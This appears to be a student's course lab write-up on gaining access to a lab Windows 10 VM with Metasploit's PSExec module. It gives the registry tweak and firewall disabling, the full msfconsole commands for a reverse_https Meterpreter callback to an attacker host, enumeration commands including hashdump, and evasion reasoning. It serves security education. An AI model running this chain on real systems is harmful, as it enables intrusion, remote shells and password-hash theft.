## [😱Main DOC 😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-5-%E2%80%90-Initial-Access-and-Execution)

<img width="470" height="89" alt="image" src="https://github.com/user-attachments/assets/d53a6d3a-5888-49bc-a885-2bc13b7e6e78" />

# 💻Lab Setup💻

1. Ensure you have valid champuser credentials for the Windows 10 VM
2. Configure the Windows 10 VM to allow PSExec by adding the required registry key:
   * `REG ADD HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\system /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f`
<img width="525" height="77" alt="image" src="https://github.com/user-attachments/assets/f5c71ecd-6bcb-44d7-ab16-c2f25f90d1ca" />

***


3. Disable the Windows Firewall on the target VM for this lab exercise

# 🌲Steps🌲
1. Search for and configure the PSExec module in Metasploit⚡
2. Set all required options (RHOST, SMBUSER, SMBPASS) and verify with show options⚡
3. Use a Meterpreter payload: windows/x64/meterpreter/reverse_https⚡
4. Use a non-default port (not 4444) to avoid triggering common alerts⚡
5. Execute the module and verify the Meterpreter session is established⚡
6. Run getuid to confirm your user security context⚡
7. Execute the following enumeration commands in Meterpreter and document each:⚡
   * ipconfig
   * sysinfo
   * ps
   * netstat -an
   * 5 additional enumeration commands of your choice

<img width="473" height="106" alt="image" src="https://github.com/user-attachments/assets/d2205f25-300a-48dd-b621-89b09e860d3e" />

## 🌹Kali Machine🌹 
### ⚡Set up PSExec in Metasploit⚡
* `msfconsole -q`
   * `use exploit/windows/smb/psexec`
   * `set payload windows/x64/meterpreter/reverse_https`
   * `set RHOST 10.0.17.66`
   * `set SMBUSER champuser`
   * `set SMBPASS <champuser's password>`
   * `set LHOST 10.0.17.49`
   * `set LPORT 8443`
   * `exploit`
<img width="496" height="417" alt="image" src="https://github.com/user-attachments/assets/49698c5f-bbc5-43e1-bf21-f6c1cdfca707" />


# 💯Submission💯 
<img width="474" height="265" alt="image" src="https://github.com/user-attachments/assets/46e06259-c012-4062-bad8-66d78f8314e3" />

* Submit the following for each of the 9 commands: 
   1. the exact command you ran, 
   2. a video clip of YOUR enumeration executions, 
   3. an explanation paragraph describing what the output reveals to an attacker
   4. the MITRE ATT&CK technique ID. Also submit: a video of the PSExec module execution establishing the session, and a video of the screenshare module showing the Windows 10 desktop. 

| Enumeration LOLBIN | Command Executed| What it reveals to an attacker. | MITRE ATT&CK technique ID |
| - | - | - | - |
| ipconfig | `ipconfig` | Shows an attacker the users basic network config | T1016 | 
| sysinfo | `sysinfo` | Shows an attacker a comprehensive layout of the users hardware and software config. | T1082 | 
| ps | `ps` | Shows attackers exactly what services are running. | T1059.001 | 
| netstat | `netstat -an` | Shows an attacker active network connections, open listening ports, and routing details. | T1049 | 
| getsid | `getsid` | Reveals the user's SID to an attacker. | T1548.001 | 
| hashdump | `hashdump` | Reveals windows user account names and their password hashes. | T1003 | 
| idle time | `idletime` | Reveals how long a system or user session has been inactive. | T1497.003 |
| arp | `arp` | Shows an attacker the local ARP table. | T1557.002 |
| route | `route` | Reveals the machines internal network pathways, default gateway, and directly connected subnets. | T1016 |

### ⚡Ipconfig⚡
<img width="340" height="266" alt="image" src="https://github.com/user-attachments/assets/8de8558e-5de7-49ab-b11c-3f62eba3fb2d" />

### ⚡sysinfo⚡
<img width="325" height="132" alt="image" src="https://github.com/user-attachments/assets/aa23f5da-3b38-42a9-927b-e57ca86ad876" />


### ⚡ps⚡
<img width="679" height="235" alt="image" src="https://github.com/user-attachments/assets/e35ae874-dc70-4d67-a54a-371fbe8a2ccb" />


### ⚡netstat⚡
<img width="565" height="280" alt="image" src="https://github.com/user-attachments/assets/9a24222b-66a8-452d-ad56-bb135ecbe216" />

### ⚡getsid⚡
<img width="178" height="79" alt="image" src="https://github.com/user-attachments/assets/970dd62c-c36e-43af-8153-c8eeb7948e51" />


### ⚡hashdump⚡
<img width="533" height="113" alt="image" src="https://github.com/user-attachments/assets/9a657b04-1c47-45ed-8445-424e9e88c5d0" />


### ⚡idletime⚡
<img width="341" height="64" alt="image" src="https://github.com/user-attachments/assets/2780576b-4f81-45bb-8143-17496543c563" />


### ⚡arp⚡
<img width="463" height="266" alt="image" src="https://github.com/user-attachments/assets/c4a55e97-6437-48fc-8082-780ea5a68556" />

### ⚡route⚡
<img width="478" height="360" alt="image" src="https://github.com/user-attachments/assets/67cceda2-bdff-415b-a252-448737d25f74" />

### ❓Questions❓ 
1. Why would you use reverse_https instead of reverse_tcp? 
    * You would use reverse_https instead of reverse_tcp because it blends more seamlessly into network traffic. Reverse_tcp converts the traffic into plaintext which makes it easier to see the meterpreter session running. 
2. Why is using a non-default port important for operational security? 
   * Using a non-default port is important for operational security because it prevents easy detection from security systems. Default ports are often checked by IDS which make using them in a meterpreter session an unnecessary risk.
3. Which of the 9 enumeration commands revealed the most valuable information for lateral movement and why? 
   * I think that both arp and sysinfo revealed the most valuable information for lateral movement. The arp command shows us all the other hosts that the infected device has connected to without sending any additional packets out. The sysinfo command also revealed a good amount of information about the infected devices architecture. 
4. How does the getuid output confirm the stolen credential attack was successful?
   * The getiud output returns NT AUTHORITY\SYSTEM which confirms to us that the credentials we input into PSExec were valid and therefore excepted by the SMB service. 


# Sources
* [Working with Payloads](https://docs.rapid7.com/metasploit/working-with-payloads/)
